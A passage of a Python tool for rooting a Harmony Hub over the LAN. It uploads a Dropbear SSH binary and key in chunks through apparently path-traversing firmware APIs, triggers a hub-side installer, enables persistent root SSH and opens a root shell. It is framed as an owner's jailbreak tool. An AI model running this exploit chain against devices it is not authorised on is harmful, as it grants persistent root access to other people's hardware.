            refresh_xmpp_session(xmpp, host, xmpp_port, "Refreshing XMPP session during payload upload...")
            last_xmpp_refresh = time.monotonic()
        if index == 1 or index == total_chunks or index % 25 == 0:
            print(f"  chunk {index}/{total_chunks}")
        raw_log_put(cache_traversal_path(stage_chunks_abs + "/" + name), chunks[name], f"chunk {name}", timeout=45, quiet=True)
        # Heartbeat after every chunk: keeps the app's idle watchdog alive during
        # this multi-minute phase and feeds an honest progress bar.
        emit_progress(type="progress", step="usb-root", phase="upload-chunks", index=index, total=total_chunks)

    step("Running Hub-Side Installer")
    info("Triggering the temporary automation package so the hub writes files, sets executable modes, and starts Dropbear.")
    refresh_xmpp_session(xmpp, host, xmpp_port, "Refreshing XMPP session before triggering installer...")
    triggered = False
    if hub_ids:
        print("Triggering installer through WebSocket automation discovery...")
        for hub_id in hub_ids:
            try:
                ws = WebSocketTransport(host, hub_id, hbus_port, domain)
                ws_resp = ws.call("harmony.automation?discover", {"gatewayType": package_name}, 240)
            except TimeoutError:
                print(f"websocket discover timed out for hub id {hub_id}; installer may still be running")
                triggered = True
                break
            except Exception as exc:  # noqa: BLE001
                print(f"websocket discover failed for hub id {hub_id}: {exc}")
                continue
            ws_code = response_code(ws_resp)
            print(f"websocket discover: code={ws_code or '?'} preview={response_preview(ws_resp, 700)}")
            if ws_code == "200":
                triggered = True
                selected_hub_id = hub_id
                break
            if ws_code not in ("202", "203"):
                break
            time.sleep(5)

    if not triggered:
        print("Triggering automation discovery through the selected root transport...")
        discover = xmpp.call("harmony.automation?discover", f"gatewayType={package_name}", 240)
        print_xmpp("automation discover", discover)
        if discover.code != "200":
            raise SystemExit(f"automation discover failed: code={discover.code or '?'} error={discover.error or '-'}")

    time.sleep(3)
    result = xmpp.call("connect.jsonfiletransfer?get", jft_get_body(data_traversal_path(stage_path), "result.json"), 30)
    print_xmpp("installer result", result)
    if result.code == "200" and result.payload:
        parsed = parse_json_maybe(result.payload)
        if isinstance(parsed, dict):
            print("installer_ok=" + str(parsed.get("ok")))
            if not parsed.get("ok"):
                raise SystemExit("installer reported failure: " + str(parsed.get("error")))
            info("Hub-side installer reported success.")
    return selected_hub_id, hub_ids


def wait_for_port(host: str, port: int, timeout_s: int) -> bool:
    deadline = time.time() + timeout_s
    start = time.time()
    while time.time() < deadline:
        try:
            with socket.create_connection((host, port), timeout=3):
                return True
        except OSError:
            emit_progress(
                type="progress",
                step="usb-root",
                phase="ssh-wait",
                elapsedS=round(time.time() - start, 1),
                timeoutS=timeout_s,
            )
            time.sleep(2)
    return False


def open_root_shell(host: str, private_key: pathlib.Path) -> int:
    ssh = require_tool("ssh")
    ssh = [
        ssh,
        "-i", str(private_key),
        "-o", "IdentitiesOnly=yes",
        "-o", "StrictHostKeyChecking=accept-new",
        f"root@{host}",
    ]
    print("")
    print("Opening root shell. Type 'exit' to leave it.")
    return subprocess.call(ssh)


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Root an owned Harmony Hub over LAN using the original XMPP path.")
    parser.add_argument("--host", help="Harmony Hub IP address. If omitted, prompts interactively.")
    parser.add_argument("--transport", choices=("xmpp", "post", "usb"), default="xmpp", help="Root API transport; post/usb never use XMPP or WebSocket")
    parser.add_argument("--usb-backend", choices=("auto", "hidapi", "hidraw", "winhid"), default="auto")
    parser.add_argument("--usb-device-path", default="", help="Explicit USB HID target (otherwise exactly one device is required)")
    parser.add_argument("--xmpp-port", type=int, default=DEFAULT_XMPP_PORT)
    parser.add_argument("--hbus-port", type=int, default=DEFAULT_HBUS_PORT)
    parser.add_argument("--domain", default=DEFAULT_DOMAIN)
    parser.add_argument(
        "--hub-id",
        action="append",
        help="Known numeric hub ID for the 8088 XMPP-enable preflight. Can be passed more than once.",
    )
    parser.add_argument("--ignore-saved-hub-id", action="store_true", help="do not use cached Hub IDs; useful after factory reset or when moving between hubs")
    parser.add_argument("--use-global-saved-hub-id", action="store_true", help="also load legacy global hub_id.txt handoff files that are not tied to this host")
    parser.add_argument("--clear-saved-hub-id", action="store_true", help="remove cached Hub ID handoff files before running")
    parser.add_argument("--dropbearmulti", default="", help="Local dropbearmulti file (the offline fallback); default: fetch the pinned build from the release")
    parser.add_argument("--dropbear-release", default="", help="Release tag to fetch Dropbear from, e.g. v2.6.0 or desktop-v2.6.0; default: newest")
    parser.add_argument("--private-key", default=str(default_key_path()))
    parser.add_argument("--pubkey", help="Public key to install. Default: <private-key>.pub")
    parser.add_argument("--chunk-size", type=int, default=DEFAULT_CHUNK_SIZE)
    parser.add_argument("--ssh-wait", type=int, default=120)
    parser.add_argument(
        "--xmpp-enable-wait",
        type=int,
        default=90,
        help="Seconds to wait for port 5222 after toggling enableXMPP over 8088. Default: 90.",
    )
    parser.add_argument(
        "--no-enable-xmpp",
        action="store_true",
        help="Do not try the 8088 automation-config preflight when XMPP is closed.",
    )
    parser.add_argument(
        "--enable-xmpp-only",
        action="store_true",
        help="Try to enable XMPP over 8088, then exit without installing root SSH.",
    )
    parser.add_argument("--package-name", help="Temporary package name. Default: fresh random name.")
    parser.add_argument("--no-shell", action="store_true", help="Install/start Dropbear but do not launch interactive SSH.")
    parser.add_argument("--dry-run", action="store_true", help="Validate local payload only; do not contact the hub.")
    args = parser.parse_args(argv)
    if args.transport != "xmpp" and args.enable_xmpp_only:
        parser.error("--enable-xmpp-only requires --transport xmpp")
    for name in ("xmpp_port", "hbus_port"):
        if not 1 <= getattr(args, name) <= 65535:
            parser.error(f"--{name.replace('_', '-')} must be between 1 and 65535")
    if args.ssh_wait <= 0:
        parser.error("--ssh-wait must be positive")
    return args


def main(argv: list[str] | None = None) -> None:
    args = parse_args(argv)
    step("Harmony Hub LAN Tool")
    info("This tool is for an owned Harmony Hub on the same LAN as this computer.")
    if args.enable_xmpp_only:
        info("It enables the local XMPP service without installing root SSH.")
    else:
        info("It installs persistent root SSH, then optionally opens an interactive root shell.")
    host = args.host.strip() if args.host else ""
    if not host and not args.dry_run:
        host = input("Harmony Hub IP address: ").strip()
    if not host and not args.dry_run:
        raise SystemExit("hub IP is required")
    if args.xmpp_enable_wait < 5:
        raise SystemExit("--xmpp-enable-wait must be at least 5 seconds")
    if args.clear_saved_hub_id and not args.dry_run:
        removed = delete_saved_hub_ids(host)
        print("cleared_saved_hub_id_files=" + (",".join(removed) if removed else "none"))

    if args.enable_xmpp_only:
        if args.no_enable_xmpp:
            raise SystemExit("--enable-xmpp-only conflicts with --no-enable-xmpp")
        if args.dry_run:
            print("dry_run=true")
            info("Dry run complete: no network calls were made.")
            return
        step("Enable XMPP Only")
        info("Trying the Harmony app's automation-config toggle over 8088, then exiting.")
        if not enable_xmpp_with_websocket(
            host,
            args.hbus_port,
            args.domain,
            collect_xmpp_enable_hub_ids(
                host,
                args.hbus_port,
                args.hub_id,
                ignore_saved=args.ignore_saved_hub_id,
                use_global_saved=args.use_global_saved_hub_id,
            ),
            args.xmpp_port,
            args.xmpp_enable_wait,
        ):
            raise SystemExit(
                "XMPP is not reachable and the 8088 enableXMPP preflight did not open it. "
                "Try passing --hub-id <id>, or enable XMPP once in the Harmony app."
            )
        info("XMPP enable-only run complete.")
        return

    dropbearmulti = resolve_input_path(args.dropbearmulti) if args.dropbearmulti else None
    private_key = pathlib.Path(args.private_key).expanduser()
    public_key = pathlib.Path(args.pubkey).expanduser() if args.pubkey else pathlib.Path(str(private_key) + ".pub")
    package_name = validate_package_name(args.package_name or fresh_package_name())
    stage_path = f"/data/{package_name}_stage"

    step("Local Payload Checks")
    info("Checking the Dropbear binary, SSH key, package name, and chunk limits before touching the hub.")
    bundled = SCRIPT_DIR / "dropbearmulti"
    source = ""
    dropbear_bytes: bytes | None = None
    if dropbearmulti is not None:
        try:
            dropbear_bytes = dropbear_source.load_local(dropbearmulti)
        except dropbear_source.DropbearSourceError as exc:
            raise SystemExit(str(exc)) from exc
        source = str(dropbearmulti)
    elif bundled.is_file():
        try:
            dropbear_bytes = dropbear_source.load_local(bundled)
        except dropbear_source.DropbearSourceError as exc:
            raise SystemExit(str(exc)) from exc
        source = str(bundled)
    elif args.dry_run:
        info(f"Dropbear would be fetched from {args.dropbear_release or 'the newest release'} and checked against SHA-256 {dropbear_source.DROPBEAR_SHA256}.")
    else:
        try:
            dropbear_bytes, source = dropbear_source.load(tag=args.dropbear_release)
        except dropbear_source.DropbearSourceError as exc:
            raise SystemExit(str(exc)) from exc
    if dropbear_bytes is not None:
        machine = elf_machine_bytes(dropbear_bytes)
        if machine is None:
            raise SystemExit("dropbearmulti is not an ELF binary")
        if machine[0] != 8:
            raise SystemExit(f"expected MIPS dropbearmulti, got {machine[1]} machine={machine[0]}")
    if args.chunk_size < 256 or args.chunk_size > 1500:
        raise SystemExit("--chunk-size must be between 256 and 1500 for this firmware's log-write size limit")

    if args.dry_run:
        if dropbear_bytes is not None:
            print(f"dropbearmulti={source}")
            print(f"dropbearmulti_sha256={hashlib.sha256(dropbear_bytes).hexdigest()}")
            print(f"dropbearmulti_elf_machine={machine[0]} ({machine[1]})")
            if public_key.is_file():
                manifest, chunks = build_payload(dropbear_bytes, public_key, args.chunk_size)
                print(f"payload_files={len(manifest['files'])} payload_chunks={len(chunks)}")
        else:
            print("dropbearmulti=release (not downloaded in a dry run)")
        print("dry_run=true")
        info("Dry run complete: no network calls or local changes were made. SSH key matching was not tested.")
        return

    if dropbear_bytes is None:
        raise SystemExit("Dropbear was not prepared; run again without --dry-run.")
    if not args.no_shell:
        require_tool("ssh")
    ensure_keypair(private_key, public_key)
    if not public_key.is_file():
        raise SystemExit(f"public key not found: {public_key}")

    manifest, chunks = build_payload(dropbear_bytes, public_key, args.chunk_size)
    print(f"dropbearmulti={source}")
    print(f"dropbearmulti_sha256={hashlib.sha256(dropbear_bytes).hexdigest()}")
    print(f"dropbearmulti_elf_machine={machine[0]} ({machine[1]})")
    print(f"pubkey={public_key}")
    print(f"temporary_package={package_name}")
    print(f"payload_files={len(manifest['files'])} payload_chunks={len(chunks)}")

    if args.transport == "xmpp" and not args.no_enable_xmpp:
        step("XMPP Availability")
        if is_port_open(host, args.xmpp_port):
            print(f"xmpp_port_{args.xmpp_port}_open=true")
        else:
            info("If port 5222 is closed, the tool will try the Harmony app's automation-config toggle over 8088.")
            if not enable_xmpp_with_websocket(
                host,
                args.hbus_port,
                args.domain,
                collect_xmpp_enable_hub_ids(
                    host,
                    args.hbus_port,
                    args.hub_id,
                    ignore_saved=args.ignore_saved_hub_id,
                    use_global_saved=args.use_global_saved_hub_id,
                ),
                args.xmpp_port,
                args.xmpp_enable_wait,
            ):
                raise SystemExit(
                    "XMPP is not reachable and the 8088 enableXMPP preflight did not open it. "
                    "Try passing --hub-id <id>, or enable XMPP once in the Harmony app."
                )

    step("Connecting To Hub")
    info(f"Selected root API transport: {args.transport} (target {host}).")
    usb_options: Any = None
    if args.transport == "post":
        transport = JsonRootTransport(HttpPostTransport(host, args.hbus_port))
    elif args.transport == "usb":
        import harmony_usb_bridge as usb
        usb_options = usb.parse_args(["--backend", args.usb_backend, "--device-path", args.usb_device_path])
        transport = JsonRootTransport(usb.UsbHbusTransport(usb_options))
    else:
        transport = XmppTransport(host, args.xmpp_port)
    try:
        try:
            xmpp = transport.__enter__()
            sysinfo = xmpp.call("connect.sysinfo?get", "", 15)
        except Exception as exc:  # noqa: BLE001
            if not _is_connection_or_timeout_error(exc):
                raise
            # Only treat an initial timeout as a discovery wedge if a hub port
            # was accepting or USB was enumerated (not a wrong IP / offline hub).
            if args.transport != "usb" and not (
                is_port_open(host, args.hbus_port, timeout=1.0) or is_port_open(host, args.xmpp_port, timeout=1.0)
            ):
                raise
            print(f"Initial hub connection stopped answering: {exc}")
            step("Restarting Hub To Catch Startup Window")
            recover_from_wedged_boot(
                transport,
                host,
                args.xmpp_port,
                args.hbus_port,
                args.domain,
                "",
                usb_args=usb_options,
            )
            xmpp = transport
            sysinfo = xmpp.call("connect.sysinfo?get", "", 15)
        print_xmpp("connect.sysinfo?get", sysinfo)
        info("Hub responded; continuing with the installer.")
        hub_id, hub_id_candidates = upload_and_install(
            xmpp,
            host,
            args.xmpp_port,
            args.hbus_port,
            args.domain,
            package_name,
            stage_path,
            manifest,
            chunks,
            sysinfo.payload,
            usb_args=usb_options,
        )
    finally:
        transport.__exit__(None, None, None)

    if hub_id:
        step("Hub ID Handoff")
        print(f"hub_id={hub_id}")
        if hub_id_candidates:
            print("hub_id_candidates=" + ",".join(hub_id_candidates))
        for path in save_hub_id_handoff(host, hub_id, hub_id_candidates):
            print(f"wrote_hub_id_file={path}")
        info("The Harmony Hub Control web UI installer reads the per-user handoff file automatically.")
    else:
        print("")
        print("No Hub ID handoff written. On a fresh hub this is expected; provision before installing the web UI.")

    step("Waiting For SSH")
    info("The installer has finished; waiting for Dropbear to listen on port 22.")
    print(f"Waiting for SSH on {host}:{DEFAULT_SSH_PORT}...")
    ssh_up = wait_for_port(host, DEFAULT_SSH_PORT, args.ssh_wait)
    print("ssh_port_22_open=" + str(ssh_up))
    if not ssh_up:
        raise SystemExit("Dropbear did not open port 22 inside the wait window")
    if not args.no_shell:
        step("Opening Root Shell")
        info("If OpenSSH reports a changed host key, verify that this is your hub before replacing the known_hosts entry.")
        ssh_code = open_root_shell(host, private_key)
        if ssh_code != 0:
            print("")
            print("WARNING: SSH is installed and port 22 is open, but the final SSH client exited with code " + str(ssh_code) + ".")
            print("For a host-key warning, verify the hub identity before removing its old known_hosts entry and reconnecting:")
            print(f"  ssh -i {private_key} -o IdentitiesOnly=yes root@{host}")
        return
    step("Done")
    print(f"Root SSH is ready: ssh -i {private_key} root@{host}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        raise SystemExit("\nInterrupted")
